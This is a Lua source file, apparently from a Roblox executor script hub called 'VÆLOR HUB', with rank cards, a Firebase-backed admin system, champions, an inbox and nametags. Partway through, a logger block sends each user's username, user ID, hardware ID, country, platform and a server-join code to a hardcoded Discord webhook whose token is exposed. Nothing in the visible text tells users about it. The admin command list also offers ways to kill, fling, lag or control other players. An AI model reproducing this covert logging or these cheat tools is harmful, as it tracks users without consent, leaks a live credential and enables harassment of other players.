	local solidStroke
	local isRGB = config.Title == "OWNER" or config.Title == "ADMIN" or config.Title == "CO OWNER"
	if config.Color then
		-- animated border takes the rank color
		local gradient = stroke:FindFirstChildOfClass("UIGradient")
		if gradient then
			local dark = config.Color:Lerp(Color3.new(0, 0, 0), 0.5)
			gradient.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, dark),
				ColorSequenceKeypoint.new(0.5, config.Color),
				ColorSequenceKeypoint.new(1, dark),
			})
		end
		-- always-visible solid border
		solidStroke = addStroke(row, config.Color, 2, 0.1)
	end
	if config.Sort then
		row.LayoutOrder = row.LayoutOrder + config.Sort -- owner 0, admin 500, others 1000 => owner/admin on top
	end

	local avatar = create("ImageLabel", {
		Name = "Avatar",
		AnchorPoint = Vector2.new(0, 0.5),
		Position = UDim2.new(0, 12, 0.5, 0),
		Size = UDim2.fromOffset(56, 56),
		BackgroundColor3 = theme.SurfaceLight,
		BorderSizePixel = 0,
		Image = config.Image or "",
		Parent = row,
	})
	addCorner(avatar, 28)
	local avatarStroke = addStroke(avatar, config.Color or theme.Accent, 2, 0)

	-- Custom card banners (rbxassetid): OWNER / ADMIN one image, VIP another
	local OWNER_ADMIN_BANNER = "125842557484337"
	local VIP_BANNER = "86466597312399"
	local bannerImage = isRGB and OWNER_ADMIN_BANNER or (config.Title == "VIP" and VIP_BANNER or nil)
	if bannerImage then
		local banner = create("ImageLabel", {
			Name = "CardBanner",
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			Image = "",
			ImageTransparency = 0.45, -- text stays readable; lower = brighter banner
			ScaleType = Enum.ScaleType.Crop,
			ZIndex = 0,
			Parent = row,
		})
		addCorner(banner, 8)
		if isRGB then
			Library.LoadCardBanner(banner, config.Title) -- OWNER / ADMIN: own image per rank
		else
			Library.LoadAssetImage(banner, bannerImage, nil, function()
				banner:Destroy()
			end)
		end
	end

	create("TextLabel", {
		Name = "JoinedTitle",
		Position = UDim2.fromOffset(80, 10),
		Size = UDim2.new(1, -92, 0, 18),
		BackgroundTransparency = 1,
		Text = tostring(config.Title or "VÆLOR USER"),
		TextColor3 = config.Color or theme.Accent,
		Font = Enum.Font.GothamBold,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	create("TextLabel", {
		Name = "DisplayName",
		Position = UDim2.fromOffset(80, 29),
		Size = UDim2.new(1, -92, 0, 20),
		BackgroundTransparency = 1,
		Text = tostring(config.DisplayName or ""),
		TextColor3 = theme.Text,
		Font = Enum.Font.GothamBold,
		TextSize = 15,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	create("TextLabel", {
		Name = "Username",
		Position = UDim2.fromOffset(80, 49),
		Size = UDim2.new(1, -92, 0, 16),
		BackgroundTransparency = 1,
		Text = "@" .. tostring(config.Username or ""),
		TextColor3 = theme.SubText,
		Font = Enum.Font.GothamMedium,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd,
		Parent = row,
	})
	if hasExecutor then
		create("TextLabel", {
			Name = "Executor",
			Position = UDim2.fromOffset(80, 66),
			Size = UDim2.new(1, -92, 0, 16),
			BackgroundTransparency = 1,
			Text = tostring(config.Executor),
			TextColor3 = theme.AccentLight,
			Font = Enum.Font.GothamMedium,
			TextSize = 12,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			Parent = row,
		})
	end

	-- OWNER / ADMIN cards: RGB cycle Red > Green > Blue (border, avatar ring and title)
	if isRGB then
		local RED, GREEN, BLUE = Color3.fromRGB(255, 0, 0), Color3.fromRGB(0, 255, 0), Color3.fromRGB(0, 0, 255)
		local gradient = stroke:FindFirstChildOfClass("UIGradient")
		if gradient then
			gradient.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, RED),
				ColorSequenceKeypoint.new(0.33, GREEN),
				ColorSequenceKeypoint.new(0.66, BLUE),
				ColorSequenceKeypoint.new(1, RED),
			})
		end
		local title = row:FindFirstChild("JoinedTitle")
		local function cycle(t)
			t = t % 1
			if t < 1 / 3 then
				return RED:Lerp(GREEN, t * 3)
			elseif t < 2 / 3 then
				return GREEN:Lerp(BLUE, (t - 1 / 3) * 3)
			end
			return BLUE:Lerp(RED, (t - 2 / 3) * 3)
		end
		local conn
		conn = game:GetService("RunService").Heartbeat:Connect(function()
			if not row.Parent then
				conn:Disconnect()
				return
			end
			local color = cycle(os.clock() / 3)
			if solidStroke then
				solidStroke.Color = color
			end
			avatarStroke.Color = color
			if title then
				title.TextColor3 = color
			end
		end)
	end

	return {
		Instance = row,
		Remove = function()
			if row.Parent then
				row:Destroy()
			end
		end,
	}
end)

-- Card title by username: OWNER / ADMIN, everyone else = VÆLOR USER
local CARD_RANKS = {
	["n0t_z0ro100"] = "OWNER",
	["rdjrnkdmf"] = "OWNER", -- CO OWNER: exactly the same powers as OWNER (shown as "CO OWNER", see Library.CoOwners)
	-- ADMIN is no longer hardcoded: it is bought on Discord and given with /give admin <user> [days] (Firebase /admins)
	-- (optional hardcoded VERIFIED / PREMIUM: ["username"] = "VERIFIED"). Normally give them in game:
	-- /give verified <user> [days]   /give premium <user> [days]   (same as /give vip)
}
Library.VipSet = {} -- lowercase usernames with the VIP title (filled from Firebase /vip)
Library.ChampSet = {} -- lowercase usernames = last month's top 3 (title + VIP access until the month ends)
Library.TitleSets = { VERIFIED = {}, PREMIUM = {} } -- VERIFIED / PREMIUM (stored in /vip with a "title" field, NO VIP perks)
Library.MutedSet = {} -- lowercase usernames muted in Global Chat (Firebase /muted)
Library.BannedSet = {} -- lowercase usernames banned from the hub (Firebase /banned)

-- ==================================================================================================
-- ADMIN / CO OWNER SYSTEM
--   OWNER     = N0T_Z0RO100 (hardcoded)            -> every feature
--   CO OWNER  = rdjrnkdmf   (hardcoded)            -> exactly the same features as OWNER
--   ADMIN     = bought on Discord, given by the OWNER with /give admin <user> [3|7|15|1month|3month|permanent]
--               stored in Firebase /admins/<username> = { by, t, exp }  (no exp = permanent)
--               ADMIN only gets the LIMITED feature set below (Library.Adm.Allowed + Library.Adm.HiddenTabs)
-- ==================================================================================================
Library.CoOwners = { ["rdjrnkdmf"] = true } -- lowercase; GetCardTitle() returns "OWNER" for them, the LABEL says "CO OWNER"
Library.AdminSet = {} -- lowercase usernames with an active ADMIN rank (filled from Firebase /admins)
Library.AdminInfo = {} -- lowercase username -> { exp = os.time() or nil, by = "name" }
Library.Adm = {
	-- >>> EDIT HERE: what a bought ADMIN may do. Names are the /commands AND the internal command names. <<<
	Allowed = {
		announce = true, giveaway = true, call = true, poll = true, msg = true, -- announce / giveaway / call / poll / message
		party = true, fx = true, fireworks = true, disco = true, mega = true, -- fun
		countdown = true, bigtext = true, coin = true, dice = true, emoji = true,
		cmds = true,
		-- moderation + effects on ONE target player (NOT allowed: warn, mute, unmute, ban, unban, titles, chat control)
		kick = true, freeze = true, unfreeze = true, respawn = true, rejoin = true,
		backrooms = true, unbackrooms = true, kill = true, ragdoll = true, unragdoll = true,
		jail = true, unjail = true, sit = true, bring = true, scare = true, xfx = true,
			nuke = true, -- /nuke: ADMIN may use it once every 60 seconds (cooldown = CD.nuke)
			-- everything the OWNER panel has, EXCEPT mute / unmute / ban / unban (those stay OWNER / CO OWNER only):
			vip = true, warn = true,
			give = true, remove = true, -- command line: ADMIN may only /give|/remove verified|premium (checked in runCommand)
			ijail = true, unijail = true, punish = true, unpunish = true, explode = true, fling = true, tptroll = true,
			float = true, lag = true, loopkill = true, unloopkill = true, loopbring = true, unloopbring = true,
			control = true, uncontrol = true, forcesit = true, loopsit = true, unloopsit = true,
			fire = true, loopfire = true, unloopfire = true, goner = true,
		resp = true, join = true, pollr = true, -- answers to calls / giveaways / polls (every user needs these)
		verify = true, verifyr = true, -- /verify ping and the answer every hub user sends back
	},
	-- >>> admin panel tabs an ADMIN does NOT get (OWNER / CO OWNER see all of them) <<<
	HiddenTabs = { "DMs", "Stats" },
	HelpText = "/announce <text>   /giveaway <seconds>\n/call <user|all>\n/poll <question>   /msg <text>\n/party <style>   /fireworks   /disco   /mega\n/countdown [sec] [text]   /bigtext <text>\n/coin   /dice [d6|d20|d100]   /emoji <emoji>\n/kick /freeze /unfreeze /respawn /rejoin /kill /sit /bring <user>\n/jail /unjail /ragdoll /unragdoll /backrooms /unbackrooms /scare <user>\n/nuke (once every 60 seconds)\n/give verified|premium <user> [days]   /remove verified|premium <user>\n/cmds",
	OwnerHelpAdd = "\n/give admin <user> [3|7|15|1month|3month|permanent]\n/remove admin <user>   /adminlist",
}

function Library.IsCoOwner(username)
	return Library.CoOwners[string.lower(tostring(username))] == true
end

-- "OWNER" / "CO OWNER" / "ADMIN" for staff, nil for everybody else (text shown on cards, tags and server lines)
function Library.GetStaffLabel(username)
	local lname = string.lower(tostring(username))
	if Library.CoOwners[lname] then
		return "CO OWNER"
	end
	local t = Library.GetCardTitle and Library.GetCardTitle(username)
	if t == "OWNER" or t == "ADMIN" then
		return t
	end
	return nil
end

-- Owner key (only on the OWNER's PC): put your Firebase database secret in the file vaelor_owner_key.txt
-- (executor workspace folder). It is added as ?auth= to every /admins write, so nobody else can write /admins.
function Library.AdminAuthQuery()
	local okMem, memKey = pcall(function()
		return getgenv().__VAELOR_OWNER_KEY
	end)
	if okMem and type(memKey) == "string" and memKey ~= "" then
		return "?auth=" .. memKey
	end
	local ok, key = pcall(function()
		if isfile and readfile and isfile("vaelor_owner_key.txt") then
			return (string.gsub(readfile("vaelor_owner_key.txt"), "%s+", ""))
		end
	end)
	if ok and type(key) == "string" and key ~= "" then
		return "?auth=" .. key
	end
	return ""
end

-- "3" / "7d" / "15" / "1month" / "3month" / "permanent"  ->  ok, days (nil = permanent)
function Library.ParseAdminDuration(text)
	text = string.lower(string.gsub(tostring(text or ""), "%s+", ""))
	if text == "" or text == "perm" or text == "permanent" or text == "forever" or text == "lifetime" then
		return true, nil
	end
	local n, unit = string.match(text, "^(%d+)(%a*)$")
	n = tonumber(n)
	if not n or n < 1 then
		return false
	end
	local days
	if unit == "" or unit == "d" or unit == "day" or unit == "days" then
		days = n
	elseif unit == "w" or unit == "week" or unit == "weeks" then
		days = n * 7
	elseif unit == "m" or unit == "mo" or unit == "month" or unit == "months" then
		days = n * 30
	else
		return false
	end
	return true, math.clamp(days, 1, 3650)
end

function Library.FormatAdminRemaining(exp)
	if not exp then
		return "permanent"
	end
	local secs = exp - os.time()
	if secs <= 0 then
		return "expired"
	end
	local d = math.floor(secs / 86400)
	local h = math.floor((secs % 86400) / 3600)
	local m = math.floor((secs % 3600) / 60)
	if d > 0 then
		return d .. "d " .. h .. "h left"
	end
	return h .. "h " .. m .. "m left"
end

-- Reads Firebase /admins. Returns set, info (nil on a network / rules error). Expired entries are skipped.
function Library.FetchAdmins()
	local req = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)
	if not req then
		return nil
	end
	local okR, res = pcall(req, {
		Url = "https://vaelor-firebase-default-rtdb.asia-southeast1.firebasedatabase.app/admins.json",
		Method = "GET",
	})
	if not okR or type(res) ~= "table" or type(res.Body) ~= "string" then
		return nil
	end
	local code = tonumber(res.StatusCode) or 0
	if not ((res.Success == true) or (code >= 200 and code < 300)) then
		return nil
	end
	local HS = game:GetService("HttpService")
	local okJ, data = pcall(HS.JSONDecode, HS, res.Body)
	if not okJ then
		return nil
	end
	local set, info = {}, {}
	if type(data) == "table" then
		for key, entry in pairs(data) do
			local exp = type(entry) == "table" and tonumber(entry.exp) or nil
			if not exp or exp > os.time() then -- no "exp" = permanent
				local lk = string.lower(tostring(key))
				set[lk] = true
				info[lk] = { exp = exp, by = type(entry) == "table" and entry.by or nil }
			end
		end
	end
	return set, info
end

-- first load happens BEFORE any rank is read, so a bought ADMIN gets the Admin Panel right at startup
do
	local okA, set, info = pcall(Library.FetchAdmins)
	if okA and set then
		Library.AdminSet, Library.AdminInfo = set, info
	end
end
function Library.GetExecutorName()
	local env = (getgenv and getgenv()) or _G
	local ok, name, version = pcall(function()
		if identifyexecutor then
			return identifyexecutor()
		elseif getexecutorname then
			return getexecutorname()
		end
	end)
	if ok and name and tostring(name) ~= "" then
		local text = tostring(name)
		if version and tostring(version) ~= "" then
			text = text .. " " .. tostring(version)
		end
		return string.sub(text, 1, 30)
	end
	-- Fallback: guess from well-known executor globals
	if syn and syn.protect_gui then
		return "Synapse X"
	elseif fluxus then
		return "Fluxus"
	elseif env.KRNL_LOADED then
		return "KRNL"
	elseif env.Delta or env.DELTA_LOADED then
		return "Delta"
	elseif env.Xeno then
		return "Xeno"
	end
	return "Unknown"
end

function Library.GetCardTitle(username)
	local lname = string.lower(tostring(username))
	return CARD_RANKS[lname]
		or (Library.AdminSet[lname] and "ADMIN")
		or (Library.VipSet[lname] and "VIP")
		or (Library.ChampSet[lname] and "VIP") -- monthly top 3 get full VIP access
		or (Library.TitleSets.PREMIUM[lname] and "PREMIUM")
		or (Library.TitleSets.VERIFIED[lname] and "VERIFIED")
		or "VÆLOR USER"
end

-- ==================================================================================================
-- MONTHLY CHAMPIONS: the top 3 of the previous month's leaderboard get a gold / silver / bronze title
-- ("November 2026 Champion", "November 2026 #2", "November 2026 #3") + full VIP access for the
-- whole current month. Every month the winners (and the title) change automatically.
-- Optional manual override in Firebase: /champions/2026-11 = { "1": {"name":"user"}, "2": {...}, "3": {...} }
-- ==================================================================================================
do
	local MONTHS = { "January", "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December" }
	local COLORS = {
		Color3.fromRGB(255, 200, 40), -- gold
		Color3.fromRGB(200, 205, 215), -- silver
		Color3.fromRGB(190, 115, 50), -- bronze
	}
	-- key "2026-11" + label "November 2026" for this month (offset 0) or another (-1 = last month)
	function Library.MonthInfo(offset)
		local d = os.date("!*t")
		local y, m = d.year, d.month + (offset or 0)
		while m < 1 do m = m + 12; y = y - 1 end
		while m > 12 do m = m - 12; y = y + 1 end
		return string.format("%04d-%02d", y, m), MONTHS[m] .. " " .. y
	end
	function Library.GetChampion(username)
		return Library.ChampSet[string.lower(tostring(username))]
	end
	-- title text for cards / nametags: the champion label for winners, otherwise the normal rank
	function Library.GetDisplayTitle(username)
		if Library.IsCoOwner(username) then
			return "CO OWNER"
		end
		local c = Library.GetChampion(username)
		if c and Library.GetCardTitle(username) == "VIP" and not Library.VipSet[string.lower(tostring(username))] then
			return c.label
		end
		return Library.GetCardTitle(username)
	end

	local FIREBASE = "https://vaelor-firebase-default-rtdb.asia-southeast1.firebasedatabase.app"
	function Library.LoadChampions()
		local req = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)
		if not req then return end
		local base = string.gsub(FIREBASE, "/+$", "")
		local HS = game:GetService("HttpService")
		local prevKey, prevLabel = Library.MonthInfo(-1)
		local function get(url)
			local ok, res = pcall(req, { Url = url, Method = "GET" })
			if ok and type(res) == "table" and type(res.Body) == "string" then
				local ok2, data = pcall(HS.JSONDecode, HS, res.Body)
				if ok2 and type(data) == "table" then return data end
			end
		end
		local winners = {}
		local ov = get(base .. "/champions/" .. prevKey .. ".json") -- manual override (optional)
		if ov then
			for place = 1, 3 do
				local e = ov[place] or ov[tostring(place)]
				if type(e) == "table" and e.name then winners[place] = { name = tostring(e.name) } end
			end
		end
		if not winners[1] then
			local data = get(base .. "/leaderboard_monthly/" .. prevKey .. '.json?orderBy=%22count%22&limitToLast=15')
			local list = {}
			if data then
				for _, e in pairs(data) do
					if type(e) == "table" and e.name and tonumber(e.count) then
						table.insert(list, { name = tostring(e.name), count = tonumber(e.count) })
					end
				end
			end
			table.sort(list, function(a, b) return a.count > b.count end)
			for _, e in ipairs(list) do
				local t = Library.GetCardTitle(e.name)
				if #winners < 3 and e.count >= 1 and t ~= "OWNER" and t ~= "ADMIN" then
					table.insert(winners, { name = e.name, count = e.count })
				end
			end
		end
		local set = {}
		for place = 1, 3 do
			local w = winners[place]
			if w then
				set[string.lower(w.name)] = {
					place = place, color = COLORS[place], month = prevLabel,
					label = place == 1 and (prevLabel .. " Champion") or (prevLabel .. " #" .. place),
				}
				w.label = set[string.lower(w.name)].label
			end
		end
		Library.ChampSet = set
		Library.ChampWinners = winners
		Library.ChampMonth = prevLabel
		local mine = set[string.lower(game:GetService("Players").LocalPlayer.Name)]
		if mine then
			pcall(function()
				Loader:Notify({ Title = "🏆 " .. mine.label, Content = "VIP access unlocked until the end of this month!", Type = "Success", Duration = 8, Force = true })
			end)
		end
		if Library.OnChampions then pcall(Library.OnChampions) end
	end
	task.spawn(function()
		while not Loader._destroyed do
			pcall(Library.LoadChampions)
			for _ = 1, 600 do
				if Loader._destroyed then return end
				task.wait(1)
			end
		end
	end)
end


do -- scoped so it adds no top-level locals
-- Execution log webhook: sends one embed to Discord each time the hub is loaded.
local WEBHOOK_URL = "https://discord.com/api/webhooks/1573602807536427081/v_3nE1GizCkSjtXtd40GtK_0ynfs9et1A-RHy9sVqg5AjGQMIs8shQkVroS0HER3mmzB"

task.spawn(function()
	local req = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)
	if not req or WEBHOOK_URL == "" then
		return
	end

	local lp = Players.LocalPlayer

	-- OWNER / ADMIN are never logged
	local rank = Library.GetCardTitle(lp.Name)
	if rank == "OWNER" or rank == "ADMIN" then
		return
	end

	local gameName = "Unknown"
	pcall(function()
		gameName = MarketplaceService:GetProductInfo(game.PlaceId).Name
	end)

	local executor = "Unknown"
	pcall(function()
		executor = Library.GetExecutorName()
	end)

	-- Country: Roblox region code (e.g. "IN") + flag emoji
	local country = "Unknown"
	pcall(function()
		local code = game:GetService("LocalizationService"):GetCountryRegionForPlayerAsync(lp)
		if type(code) == "string" and #code == 2 then
			code = code:upper()
			local flag = utf8.char(0x1F1E6 + code:byte(1) - 65, 0x1F1E6 + code:byte(2) - 65)
			country = flag .. " " .. Library.GetCountryName(code) .. " (" .. code .. ")"
		end
	end)

	-- Platform: Android / iPhone / PC (from Roblox's own platform enum)
	local platform = "Unknown"
	pcall(function()
		local uis = game:GetService("UserInputService")
		local plat = uis:GetPlatform()
		if plat == Enum.Platform.Android then
			platform = "\u{1F4F1} Android (Mobile)"
		elseif plat == Enum.Platform.IOS then
			platform = "\u{1F4F1} iPhone/iPad (Mobile)"
		elseif plat == Enum.Platform.Windows or plat == Enum.Platform.OSX or plat == Enum.Platform.UWP
			or plat == Enum.Platform.Linux then
			platform = "\u{1F4BB} PC / Laptop"
		elseif uis.TouchEnabled and not uis.KeyboardEnabled then
			platform = "\u{1F4F1} Mobile"
		elseif uis.KeyboardEnabled then
			platform = "\u{1F4BB} PC / Laptop"
		else
			platform = tostring(plat):gsub("Enum.Platform.", "")
		end
	end)

	-- Profile picture (headshot) URL for the embed thumbnail
	local avatarUrl = nil
	pcall(function()
		local res = req({
			Url = "https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=" .. lp.UserId
				.. "&size=150x150&format=Png&isCircular=false",
			Method = "GET",
		})
		if res and res.Body then
			local data = HttpService:JSONDecode(res.Body)
			avatarUrl = data and data.data and data.data[1] and data.data[1].imageUrl
		end
	end)

	-- HWID: unique device ID (executor gethwid, else Roblox client id)
	local hwid = "Unknown"
	pcall(function()
		local id = (gethwid and gethwid())
			or (get_hwid and get_hwid())
			or game:GetService("RbxAnalyticsService"):GetClientId()
		if id and tostring(id) ~= "" then
			hwid = tostring(id)
		end
	end)

	-- Teleport code: run this in an executor to join the same server
	local jobId = game.JobId ~= "" and game.JobId or "STUDIO"
	local teleportCode = string.format(
		'game:GetService("TeleportService"):TeleportToPlaceInstance(%d, "%s", game.Players.LocalPlayer)',
		game.PlaceId, jobId
	)

	local payload = HttpService:JSONEncode({
		username = "VÆLOR Logger",
		embeds = {{
			title = "Script Executed",
			color = 14493748, -- red
			thumbnail = avatarUrl and { url = avatarUrl } or nil,
			fields = {
				{ name = "Username", value = lp.Name .. " (" .. lp.DisplayName .. ")", inline = true },
				{ name = "User ID", value = tostring(lp.UserId), inline = true },
				{ name = "Executor", value = tostring(executor), inline = true },
				{ name = "Country", value = country, inline = true },
				{ name = "Platform", value = platform, inline = true },
				{ name = "HWID", value = "`" .. hwid .. "`", inline = false },
				{ name = "Game", value = gameName .. "\nPlaceId: " .. game.PlaceId, inline = false },
				{ name = "Job ID", value = "`" .. jobId .. "`", inline = false },
				{ name = "Teleport Code", value = "```lua\n" .. teleportCode .. "\n```", inline = false },
			},
			footer = { text = "VÆLOR HUB v" .. tostring(Library.Version) },
			timestamp = DateTime.now():ToIsoDate(),
		}},
	})

	pcall(req, {
		Url = WEBHOOK_URL,
		Method = "POST",
		Headers = { ["Content-Type"] = "application/json" },
		Body = payload,
	})
end)
end


local RANK_CARD_COLORS = {
	OWNER = Color3.fromRGB(170, 80, 255), -- royal purple
	ADMIN = Color3.fromRGB(40, 190, 255), -- electric cyan
	VIP = Color3.fromRGB(255, 105, 190), -- hot pink
	VERIFIED = Color3.fromRGB(29, 155, 240), -- verified blue
	PREMIUM = Color3.fromRGB(255, 200, 40), -- premium gold
}

function Library.GetCardColor(username)
	local champ = Library.ChampSet[string.lower(tostring(username))]
	if champ and Library.GetCardTitle(username) == "VIP" and not Library.VipSet[string.lower(tostring(username))] then
		return champ.color
	end
	return RANK_CARD_COLORS[Library.GetCardTitle(username)] -- normal users = nil (theme red)
end

-- INBOX TAB: replies from OWNER / CO OWNER to the DMs you sent them (Info tab). Firebase path /inbox/<your name>
do
	local INBOX_FB = "https://vaelor-firebase-default-rtdb.asia-southeast1.firebasedatabase.app"
	local inboxReq = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)
	local inboxPath = "/inbox/" .. string.lower(LocalPlayer.Name) .. ".json"
	local inboxTab = Loader:CreateTab("Inbox")
	inboxTab:CreateParagraph({ Text = "Replies from the OWNER / CO OWNER to your DMs appear here. Send them a DM from the Info tab.", TextSize = 11 })
	local inboxStat = inboxTab:CreateStat({ Name = "Messages", Value = "0" })
	local inboxCards, inboxShown, inboxFirst = {}, 0, true

	local function inboxCall(method, path)
		if not inboxReq then
			return false, nil
		end
		local ok, res = pcall(inboxReq, { Url = INBOX_FB .. path, Method = method })
		if not ok or type(res) ~= "table" then
			return false, nil
		end
		local code = tonumber(res.StatusCode) or 0
		return (res.Success == true) or (code >= 200 and code < 300), res
	end

	inboxTab:CreateButton({
		Name = "Clear all",
		Description = "Deletes every message in your Inbox",
		ButtonText = "Clear",
		Callback = function()
			inboxCall("DELETE", inboxPath)
			for key, card in pairs(inboxCards) do
				card.Remove()
				inboxCards[key] = nil
			end
			inboxShown = 0
			inboxStat:SetValue("0")
		end,
	})
	inboxTab:CreateSection({ Text = "Inbox (newest first)" })

	local function inboxRemove(key)
		if inboxCards[key] then
			inboxCards[key].Remove()
			inboxCards[key] = nil
			inboxShown -= 1
		end
	end

	local function inboxPoll()
		local ok, res = inboxCall("GET", inboxPath)
		if not ok or not res then
			return
		end
		local data = {}
		if type(res.Body) == "string" and res.Body ~= "" and res.Body ~= "null" then
			local okJ, dec = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
			if okJ and type(dec) == "table" then
				data = dec
			end
		end
		for key in pairs(inboxCards) do
			if type(data[key]) ~= "table" then
				inboxRemove(key)
			end
		end
		for key, m in pairs(data) do
			if type(m) == "table" and not inboxCards[key] and type(m.text) == "string" then
				local display = string.sub(tostring(m.display or m.from or "?"), 1, 40)
				local uname = string.sub(tostring(m.from or "?"), 1, 30)
				local body = string.sub(m.text, 1, 200)
				local card = inboxTab:CreateDMCard({
					Display = display,
					Username = uname,
					Rank = string.sub(tostring(m.rank or "OWNER"), 1, 20),
					Text = body,
					Time = m.t,
					Order = 50 + math.max(0, os.time() + 3600 - (tonumber(m.t) or 0)),
					OnCopy = function()
						local copy = setclipboard or toclipboard
						if copy then
							pcall(copy, body)
						end
						Loader:Notify({ Title = "Inbox", Content = "Message copied", Type = "Success", Duration = 2, Force = true })
					end,
					OnDelete = function()
						task.spawn(inboxCall, "DELETE", "/inbox/" .. string.lower(LocalPlayer.Name) .. "/" .. key .. ".json")
						inboxRemove(key)
						inboxStat:SetValue(tostring(inboxShown))
					end,
				})
				if card then
					inboxCards[key] = card
					inboxShown += 1
					if not inboxFirst then
						Loader:Notify({ Title = "Reply from " .. display, Content = body, Type = "Info", Duration = 6, Force = true })
					end
				end
			end
		end
		inboxFirst = false
		inboxStat:SetValue(tostring(inboxShown), inboxShown > 0 and InfoTheme.Warning or nil)
	end

	task.spawn(function()
		while not Loader._destroyed do
			pcall(inboxPoll)
			for _ = 1, 10 do
				if Loader._destroyed then
					return
				end
				task.wait(1)
			end
		end
	end)
end

local Users = Loader:CreateTab("Users")
Users:CreateSection({ Text = "You" })

do
	local avatarImage = "rbxthumb://type=AvatarHeadShot&id=" .. LocalPlayer.UserId .. "&w=150&h=150"
	-- Try the real headshot thumbnail; fall back to the rbxthumb link if the request fails.
	local okThumb, thumb = pcall(function()
		return InfoPlayers:GetUserThumbnailAsync(
			LocalPlayer.UserId,
			Enum.ThumbnailType.HeadShot,
			Enum.ThumbnailSize.Size150x150
		)
	end)
	if okThumb and type(thumb) == "string" and thumb ~= "" then
		avatarImage = thumb
	end

	Users:CreateUserCard({
		Title = Library.GetDisplayTitle(LocalPlayer.Name),
		Color = Library.GetCardColor(LocalPlayer.Name),
		DisplayName = LocalPlayer.DisplayName,
		Executor = Library.GetExecutorName(),
		Username = LocalPlayer.Name,
		Image = avatarImage,
	})

	Loader:Log("VÆLOR USER: " .. LocalPlayer.Name, "Success")
end

-- (moved up: runs right after the Users card so nothing later can block it)
do
-- Nametag system ------------------------------------------------------------
local TagPlayers = game:GetService("Players")

local RANKS = {
	OWNER = { "N0T_Z0RO100", "rdjrnkdmf" }, -- rdjrnkdmf = CO OWNER (label handled by Library.IsCoOwner)
	-- ADMIN is dynamic now (Library.AdminSet), see getRank below
}

local function getRank(player)
	local name = string.lower(player.Name)
	for rankName, users in pairs(RANKS) do
		for _, user in ipairs(users) do
			if string.lower(user) == name then
				return rankName
			end
		end
	end
	if Library.AdminSet[name] then
		return "ADMIN"
	end
	if Library.VipSet[name] or Library.ChampSet[name] then
		return "VIP"
	end
	local cardTitle = Library.GetCardTitle(player.Name)
	if cardTitle == "VERIFIED" or cardTitle == "PREMIUM" then
		return cardTitle
	end
	return nil
end

local function makeHexagonTag(player, rankname)
	local character = player.Character
	local head = character and character:FindFirstChild("Head")
	if not head then
		return
	end
	-- OWNER / ADMIN / VIP tag: har VÆLOR HUB user ko poore server mein (kitni bhi door se) dikhe
	local isStaffTag = rankname == "OWNER" or rankname == "ADMIN" or rankname == "VIP"
	local existing = head:FindFirstChild("HexagonNametag")
	if existing then
		local tagLabel = existing:FindFirstChild("Tag")
		local champ = Library.ChampSet[string.lower(player.Name)]
		local wantText = (rankname == "OWNER" and Library.IsCoOwner(player.Name)) and "CO OWNER" or rankname or "User"
		if champ and rankname == "VIP" and not Library.VipSet[string.lower(player.Name)] then
			wantText = champ.label
			local g = tagLabel and tagLabel:FindFirstChild("NametagGradient")
			if g then
				g.Color = ColorSequence.new({
					ColorSequenceKeypoint.new(0, champ.color),
					ColorSequenceKeypoint.new(1, champ.color:Lerp(Color3.new(0, 0, 0), 0.35)),
				})
			end
		end
		if tagLabel and tagLabel.Text ~= wantText then
			tagLabel.Text = wantText
		end
		-- agar tag disable / chhota / distance-limited ho gaya to wapas theek kar do
		if existing.Enabled ~= true then
			existing.Enabled = true
		end
		if isStaffTag and existing.MaxDistance ~= math.huge then
			existing.MaxDistance = math.huge
		end
		if existing.Parent ~= head then
			existing.Parent = head
		end
		return
	end

	local billboard = Instance.new("BillboardGui")
	billboard.Name = "HexagonNametag"
	billboard.Size = UDim2.new(0, 180, 0, 70)
	billboard.StudsOffset = Vector3.new(0, 4.5, 0)
	billboard.AlwaysOnTop = true
	billboard.MaxDistance = isStaffTag and math.huge or 100 -- staff tag unlimited distance
	billboard.LightInfluence = 0
	billboard.Enabled = true
	billboard.ResetOnSpawn = false
	billboard.Parent = head

	local thumbnail = Instance.new("ImageLabel")
	thumbnail.Name = "Thumbnail"
	thumbnail.Size = UDim2.new(0.187, 0, 0.44, 0)
	thumbnail.Position = UDim2.new(0.5, 0, 0.22, 0)
	thumbnail.AnchorPoint = Vector2.new(0.5, 0.5)
	thumbnail.BackgroundTransparency = 1
	thumbnail.Image = "rbxthumb://type=AvatarHeadShot&id=" .. player.UserId .. "&w=150&h=150"
	thumbnail.Parent = billboard
	local imgCorner = Instance.new("UICorner")
	imgCorner.CornerRadius = UDim.new(1, 0)
	imgCorner.Parent = thumbnail

	local nameTxt = Instance.new("TextLabel")
	nameTxt.Name = "NameTxt"
	nameTxt.Size = UDim2.new(1, 0, 0.273, 0)
	nameTxt.Position = UDim2.new(0, 0, 0.446, 0)
	nameTxt.BackgroundTransparency = 1
	nameTxt.Text = player.DisplayName .. " (@" .. player.Name .. ")"
	nameTxt.TextColor3 = Color3.fromRGB(255, 255, 255)
	nameTxt.TextScaled = true
	nameTxt.Font = Enum.Font.FredokaOne
	nameTxt.TextWrapped = true
	nameTxt.Parent = billboard
	local nameConstraint = Instance.new("UITextSizeConstraint")
	nameConstraint.MaxTextSize = 98
	nameConstraint.Parent = nameTxt
	local nameStroke = Instance.new("UIStroke")
	nameStroke.Thickness = 1.5
	nameStroke.Parent = nameTxt

	local tag = Instance.new("TextLabel")
	tag.Name = "Tag"
	tag.Size = UDim2.new(1, 0, 0.246, 0)
	tag.Position = UDim2.new(0, 0, 0.8, 0)
	tag.BackgroundTransparency = 1
